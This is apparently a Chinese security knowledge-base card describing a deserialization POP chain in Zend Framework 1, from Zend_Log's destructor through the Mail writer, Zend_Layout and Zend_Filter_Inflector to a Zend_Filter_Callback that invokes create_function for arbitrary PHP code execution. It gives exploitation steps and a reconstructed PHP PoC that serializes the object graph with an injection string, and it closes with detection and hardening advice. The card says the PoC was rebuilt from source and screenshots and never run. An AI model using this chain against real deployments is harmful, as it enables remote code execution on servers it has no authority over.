---
id: web-php-deserialization-zf1-loglayout-inflector-createfunction-rce
title: Zend Framework 1 反序列化 POP 链：Zend_Log __destruct 经 Mail/Layout/Inflector 到 create_function 代码注入
type: scenario
domain: web
path: web/php/deserialization
technique: zf1-log-layout-inflector-createfunction-pop-chain
tags:
- php
- deserialization
- pop-chain
- zend-framework
- zf1
- create-function
- code-injection
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V955
  verified_at: '2026-11-18T05:41:19+08:00'
  notes: 已对照原文与图03/04/06/07/08核对：调用栈、类与方法名（Zend_Log::__destruct→Zend_Log_Writer_Mail::shutdown→Zend_Layout::render→Zend_Filter_Inflector::filter→Zend_Filter_Callback::filter→create_function）与调试输出一致（PHP 7.2.9，create_function 收到20字节args串){}phpinfo();exit;/*、code 空串）。原文未给完整exp文本，卡内PoC与属性名为按源码/截图复原（confidence medium）；未实际执行PoC。
url: /docs/web/php/deserialization/web-php-deserialization-zf1-loglayout-inflector-createfunction-rce/
draft: false
kb_aliases:
- Zend Framework 1 反序列化
- ZF1 POP 链
- Zend_Log_Writer_Mail shutdown
- Zend_Layout render filter
- Zend_Filter_Inflector filter 链
- Zend_Filter_Callback create_function
---

## 一句话结论

Zend Framework 1 中 `Zend_Log::__destruct()` 会遍历可控的 `_writers` 并对每个元素调用 `shutdown()`；`Zend_Log_Writer_Mail::shutdown()` 在 `_layout` 非空时调用 `$this->_layout->render()`。把 `_layout` 设为 `Zend_Layout`，其 `render()` 在 inflector 启用时调用 `Zend_Filter_Inflector::filter(array('script' => $name))`，规则数组中放入 `_callback = 'create_function'` 的 `Zend_Filter_Callback`，受控的布局脚本名就会成为 `create_function` 的参数并拼进 eval 代码，形成任意 PHP 代码执行；要求 PHP 7.x（PHP 8.0 移除 create_function）。

## 原理

- **入口**：`Zend_Log::__destruct()` 中 `foreach ($this->_writers as $writer) { $writer->shutdown(); }`。`_writers` 完全来自反序列化数据，因此可以放入任意对象。
- **第一跳**：`Zend_Log_Writer_Mail::shutdown()`：
  ```php
  if (empty($this->_eventsToMail)) { return; }
  $this->_mail->setBodyText(implode('', $this->_eventsToMail));
  if ($this->_layout) {
      $this->_layout->events = implode('', $this->_layoutEventsToMail);
      try { $this->_mail->setBodyHtml($this->_layout->render()); } catch (Exception $e) { /* ... */ }
  }
  ```
  `_layout` 的类型没有被校验，任意带 `render()`（或 `__call`）的对象都会被调用；且 `render()` 在 `setBodyHtml()` 的实参求值阶段执行，`_mail` 是什么都不影响前置触发。
- **第二跳**：`Zend_Layout::render($name = null)`：`$name` 为空时取 `getLayout()`，即对象自身的 `_layout` 属性（可反序列化控制）；当 `inflectorEnabled()` 为真且 `getInflector()` 非空时执行 `$name = $this->_inflector->filter(array('script' => $name));`。
- **第三跳**：`Zend_Filter_Inflector::filter($source)` 遍历 `_rules`；当 `$ruleValue` 是数组时，把 `$source[$ruleName]` 的值依次交给数组中的每个过滤器，执行 `$processedPart = $ruleFilter->filter($processedPart);`。`_rules` 可由反序列化控制。
- **第四跳（sink）**：`Zend_Filter_Callback::filter($value)` 为 `$options = $this->_options; array_unshift($options, $value); return call_user_func_array($this->_callback, $options);`。设置 `_callback = 'create_function'`、`_options = ['']` 后等价于 `create_function($name, '')`。
- **为什么能执行**：PHP 7 及以前 `create_function($args, $code)` 会把 `function __lambda_func($args){ $code }` 交给 eval。把布局脚本名设为 `){}<code>;exit;/*` 形态：`)` 闭合参数表、`{}` 结束函数体，接着执行注入代码，`exit;` 终止请求，`/*` 注释掉模板剩余部分，从而不产生致命语法错误。该链的调试记录（PHP 7.2.9）显示 `create_function` 收到 20 字节 args 串 `){}phpinfo();exit;/*` 后 `phpinfo()` 成功输出，并伴随 create_function 弃用与未闭合注释告警。
- **链的亮点**：Inflector 的规则分发与 Callback 的 `call_user_func_array` 两级 filter 嵌套，把数组形态的 `array('script' => $name)` 最终还原成字符串传入 sink。

## 触发条件

- 目标部署 Zend Framework 1 且上述类可被自动加载；存在把不可信数据交给 `unserialize()` 的入口（例如控制器动作直接 `unserialize(base64_decode($_POST[...]))`）。
- PHP 7.x（`create_function` 可用；PHP 8.0 起移除）。
- 请求路径上 `create_function` 未被用其他机制拦截（`disable_functions` 对内置函数调用生效，可阻断）。

## 利用步骤

1. 确认目标使用 ZF1、PHP 版本 < 8，并确认反序列化入口。
2. 构造对象图：`Zend_Log._writers = [Zend_Log_Writer_Mail]`；Mail 的 `_eventsToMail` 非空、`_layout = Zend_Layout`；Layout 的 `_layout`（布局脚本名）设为注入串、`_inflectorEnabled = true`、`_inflector = Zend_Filter_Inflector`；Inflector 的 `_rules = ['script' => [Zend_Filter_Callback]]`；Callback 的 `_callback = 'create_function'`、`_options = ['']`。
3. `base64_encode(serialize(...))` 后提交到反序列化入口。
4. 观察响应中的代码执行结果（如 phpinfo 输出）；测试使用无害函数，结束后清理。

## PoC

重建示意（该链给出了调用栈与调试截图，但未提供完整序列化 exp 文本；类名/属性名按 ZF1 源码与截图复原）：

```php
<?php
class Zend_Log {
    protected $_writers;
    function __construct() { $this->_writers = [new Zend_Log_Writer_Mail()]; }
}
class Zend_Log_Writer_Mail {
    protected $_eventsToMail = [1];
    protected $_layoutEventsToMail = [];
    protected $_layout;
    protected $_mail;
    function __construct() {
        $this->_layout = new Zend_Layout();
        $this->_mail = new Zend_Mail();
    }
}
class Zend_Layout {
    protected $_layout = "){}phpinfo();exit;/*"; // 布局脚本名，即注入串
    protected $_inflectorEnabled = true;
    protected $_inflector;
    function __construct() { $this->_inflector = new Zend_Filter_Inflector(); }
}
class Zend_Filter_Inflector {
    protected $_rules;
    function __construct() { $this->_rules = ['script' => [new Zend_Filter_Callback()]]; }
}
class Zend_Filter_Callback {
    protected $_callback = 'create_function';
    protected $_options = [''];
}
echo base64_encode(serialize(new Zend_Log()));
```

说明：`Zend_Layout` 的 `_layout` 此处是布局脚本名（与 Mail 的同名属性分属不同对象）。调试截图中工具显示的字符串带有前导单引号，而 create_function 实际收到 20 字节的 `){}phpinfo();exit;/*`，构造时以过滤链的实际传参形态为准。

## 变体与关联

- 同一入口的另一条链把 `_layout` 换成 `Zend_Config_Writer_Yaml`，经 `call_user_func` 调用 `Zend_CodeGenerator_Php_File::write()` 写 webshell，见 [[web-php-deserialization-zf1-log-yaml-codegenerator-webshell-write]]。
- 通用 create_function 闭合注入原理（`}` 提前闭合函数体 + `//`/`/*` 注释尾部）见 [[web-php-rce-create-function-callback-gadget]]；本卡的区别是完整框架 POP 链，且注入点位于 create_function 的 args 参数位。
- Laminas（ZF 后继）的同类入口链见 [[web-php-deserialization-laminas-log-phprenderer-call-helper-rce-webshell]]。
- 变体：`Zend_Filter_Callback._callback` 同样可为 `[对象, 方法]` 数组，可换成其他方法调用 gadget；`_options` 内容决定追加参数。

## 检测与防御

- 防御：升级到 PHP 8.0+ 彻底移除 `create_function`；避免对不可信数据 `unserialize()`，改用 JSON 或 `allowed_classes` 白名单；ZF1 已停止维护，应迁移到 Laminas/ZF3+ 并保持更新。
- 检测：请求参数出现 base64 包裹的 PHP 序列化串（`O:`、`a:`、`s:`）；日志中出现 create_function 弃用告警、runtime-created function 报错；调用栈出现 `Zend_Log_Writer_Mail::shutdown`/`Zend_Filter_Inflector`/`Zend_Filter_Callback`。
- 加固：`disable_functions` 覆盖 `create_function`、`assert`、`eval` 相关能力；应用进程最小权限运行；对序列化数据做签名校验。
